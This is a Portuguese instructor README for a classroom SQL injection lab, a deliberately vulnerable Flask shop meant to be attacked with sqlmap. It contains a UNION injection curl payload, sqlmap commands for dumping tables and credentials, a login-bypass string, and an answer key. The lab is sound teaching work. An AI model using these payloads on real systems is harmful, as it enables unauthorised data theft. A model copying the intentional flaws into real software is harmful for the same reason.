# Exercício prático — "Loja Insegura" (alvo para SQLMAP)

Ambiente didático, isolado e proposital para praticar SQL Injection com o SQLMAP
em sala de aula. **Use apenas na rede isolada do roteador de treinamento, nunca
em redes de terceiros ou produção.**

## 1. O que é

Uma pequena loja fictícia em **Python (Flask) + SQLite** com duas falhas
propositais:

- `/produto?id=` — injeção clássica **UNION-based** no parâmetro `id` (sem
  placeholder/parametrização).
- `/login` — injeção **baseada em string** nos campos `usuario`/`senha` do
  formulário de login (permite bypass de autenticação).

O objetivo final ("flag") está numa terceira tabela, `segredos`, que não
aparece em nenhuma tela da aplicação — só é alcançável via SQL Injection.

Todo o app está em um único arquivo (`app.py`), sem dependências além do
Flask — não precisa de Docker, banco de dados externo, nem privilégios de
root.

## 2. Preparação (antes da aula)

No notebook que será conectado ao roteador de treinamento:

```bash
cd app
python3 -m venv .venv
.venv/bin/pip install -r requirements.txt
.venv/bin/python app.py
```

O Flask sobe em `0.0.0.0:5000` e recria o banco (`loja.db`) do zero a cada
`python app.py`. Descubra o IP do notebook na rede do roteador:

```bash
ip addr show | grep "inet "        # Linux
ipconfig                            # Windows
```

Teste localmente antes de liberar a turma:

```bash
curl "http://localhost:5000/produto?id=1"
curl -G "http://localhost:5000/produto" \
  --data-urlencode "id=0 UNION SELECT 1,usuario,senha,4 FROM usuarios-- -"
```

(`-G` com `--data-urlencode` faz o curl codificar os espaços/símbolos da
query automaticamente — colar a URL com espaços direto, mesmo entre aspas,
é rejeitado pelas versões recentes do curl com `URL rejected: Malformed
input to a URL function`.)

Se a segunda chamada retornar usuários/senhas na página, o ambiente está
pronto. Depois, valide de outro dispositivo conectado ao mesmo Wi-Fi, usando
`http://<IP_DO_NOTEBOOK>:5000/` em vez de `localhost`.

**Teste também com o SQLMAP com antecedência** (veja o gabarito na seção 5).
Se não tiver o sqlmap instalado, ele é puro Python e não exige privilégios de
root:

```bash
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git
python3 sqlmap/sqlmap.py --version
```

## 3. Passo a passo para a turma (20–30 min)

| Tempo | Atividade |
|---|---|
| 0–5 min | Demonstração rápida do SQLMAP pelo apresentador (1 comando básico ao vivo) |
| 5–20 min | Turma tenta explorar o alvo pelos próprios meios |
| 20–25 min | Quem conseguiu mostra a flag; revisão rápida do comando vencedor |
| 25–30 min | Fechamento: o que aconteceria em produção, como se proteger (prepared statements) |

Informação inicial fornecida à turma (nada além disso no começo):

> "Há uma aplicação web rodando na rede Wi-Fi 'SegSistemas-Lab'. Encontrem a
> vulnerabilidade e usem o SQLMAP para extrair a flag da tabela `segredos`."

## 4. Dicas progressivas (liberar somente se ninguém avançar)

1. **(min 5, se ninguém achou o alvo)** Informe o IP e a porta do servidor:
   `http://<IP_DO_NOTEBOOK>:5000/`
2. **(min 10, se ninguém identificou o endpoint)** Aponte a página de
   detalhes do produto: `produto?id=1`
3. **(min 15, se ninguém confirmou a injeção)** Sugira testar
   `produto?id=1'` e observar o erro de SQL na tela — isso confirma a
   injeção antes mesmo de abrir o SQLMAP.
4. **(min 18, se ninguém rodou o SQLMAP ainda)** Sugira o comando básico:
   `sqlmap -u "http://<IP>:5000/produto?id=1" --batch`
5. **(min 22, para quem já confirmou a injeção mas não chegou na flag)**
   Aponte o nome da tabela-alvo: `segredos`.

## 5. Gabarito (não mostrar à turma antes do final)

Comandos verificados de ponta a ponta contra este app (sqlmap 1.8+, SQLite):

```bash
# 1) Confirma a injeção e identifica o SGBD
sqlmap -u "http://<IP>:5000/produto?id=1" --batch

# 2) Lista as tabelas (SQLite não usa --dbs; é um único arquivo de banco)
sqlmap -u "http://<IP>:5000/produto?id=1" --batch --tables

# 3) Extrai a flag
sqlmap -u "http://<IP>:5000/produto?id=1" --batch -T segredos --dump

# Bônus: dump de credenciais dos usuários
sqlmap -u "http://<IP>:5000/produto?id=1" --batch -T usuarios --dump

# Bônus 2: bypass de login manual (sem sqlmap), no campo "usuario":
#   admin' -- -
```

## 6. Encerrar o ambiente

`Ctrl+C` no terminal onde o Flask está rodando. Para reiniciar do zero
(banco limpo), apague `app/loja.db` — ele é recriado automaticamente no
próximo `python app.py`.

## 7. Aviso ético

Esta aplicação contém vulnerabilidades **intencionais** para fins didáticos.
Não reutilize este código fora do laboratório, não a exponha na internet, e
não aplique estas técnicas contra sistemas sem autorização explícita — isso
seria crime (Lei 12.737/2012 e Lei 14.155/2021, no Brasil).
